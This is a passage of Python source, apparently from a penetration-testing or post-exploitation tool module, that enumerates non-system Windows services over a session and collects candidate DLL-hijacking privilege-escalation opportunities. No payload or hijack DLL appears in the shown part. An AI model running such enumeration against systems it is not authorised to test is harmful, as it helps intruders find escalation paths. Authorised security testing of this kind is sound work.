            if len(fields) < len(headers):
                continue
            if len(fields) > len(headers):
                fields = fields[len(fields) - len(headers):]

            svc_name = ""
            raw_path = ""
            for header, value in zip(headers, fields):
                h = header.strip()
                v = value.strip()
                if h == "Name":
                    svc_name = v
                elif h == "PathName":
                    raw_path = v

            if not svc_name or not raw_path:
                continue

            # Skip system services
            exe_path = self._extract_exe_path(raw_path)
            if exe_path.lower().startswith("c:\\windows\\"):
                continue

            service_list.append((svc_name, raw_path))

        # Analyze each candidate service (limit to avoid excessive queries)
        for svc_name, _ in service_list[:20]:
            opportunities = await self._analyze_service_dll_hijack(
                session, svc_name
            )
            for opp in opportunities:
                opp["service_name"] = svc_name
                vulnerable.append(opp)

            if len(vulnerable) >= 5:
                break

        return vulnerable


# Alias for import compatibility
DllHijackModule = ServiceDLLHijack
